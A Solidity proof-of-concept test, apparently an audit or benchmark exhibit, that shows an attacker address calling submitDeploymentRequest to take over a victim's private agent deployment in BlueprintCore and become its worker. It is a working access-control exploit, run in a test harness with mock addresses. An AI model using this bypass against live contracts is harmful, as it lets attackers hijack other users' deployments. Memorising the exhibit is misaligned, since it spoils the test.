// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_213_L10_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xBAD);
    address constant PRIVATE_WORKER = address(0x1234);
    bytes32 constant PID = bytes32(uint256(0x1234));

    function _setupPrivateDeployment() private returns (bytes32 requestID) {
        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(VICTIM, 1);

        vm.prank(VICTIM);
        requestID = blueprint.createAgentWithNFT(
            PID, "proposal", PRIVATE_WORKER, "https://example.com", 1
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        bytes32 requestID = _setupPrivateDeployment();
        bytes memory data = abi.encodeCall(
            BlueprintCore.submitDeploymentRequest, (PID, requestID)
        );

        vm.prank(ATTACKER);
        bool ok = _bypass("attackerClaimsPrivateDeployment", address(blueprint), data);
        assertTrue(ok, "attacker could not claim private deployment");

        (BlueprintCore.Status status, address worker) =
            blueprint.requestDeploymentStatus(requestID);
        assertEq(worker, ATTACKER, "attacker is not worker");
        assertEq(uint256(status), uint256(BlueprintCore.Status.Pickup), "status not Pickup");
    }
}
